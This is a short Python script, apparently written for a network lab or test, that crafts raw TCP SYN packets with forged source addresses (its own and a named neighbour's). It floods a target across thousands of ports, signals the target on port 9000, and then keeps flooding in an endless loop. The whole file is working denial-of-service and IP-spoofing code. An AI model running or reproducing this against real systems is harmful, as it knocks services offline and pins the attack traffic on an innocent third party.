"""Runs in a machine that means harm to its neighbour: it says that it opens connections, in its own name and in the neighbour's."""

import socket
import struct
import sys
import time

far, neighbour = sys.argv[1:]
raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
    s.connect((far, 9))
    own = s.getsockname()[0]


def opening(source: str, port: int, to: int) -> bytes:
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, 0, 0, 64, 6, 0, socket.inet_aton(source), socket.inet_aton(far))
    return ip + struct.pack("!HHIIBBHHH", port, to, 1, 0, 5 << 4, 2, 1024, 0, 0)


def flood(to: int, pause: float) -> None:
    for port in range(1024, 21024):
        if port % 16 == 0:
            time.sleep(pause)
        for source in (own, neighbour):
            try:
                raw.sendto(opening(source, port, to), (far, 0))
            except OSError:
                time.sleep(0.01)


flood(10, 0.002)
with socket.create_connection((far, 9000)) as s:  # more than its share has been said, in either name
    s.sendall(b"new flooded -\n")
for to in range(11, sys.maxsize):  # and it never stops, but leaves the server's processors to the others
    flood(11 + to % 1000, 0.5)
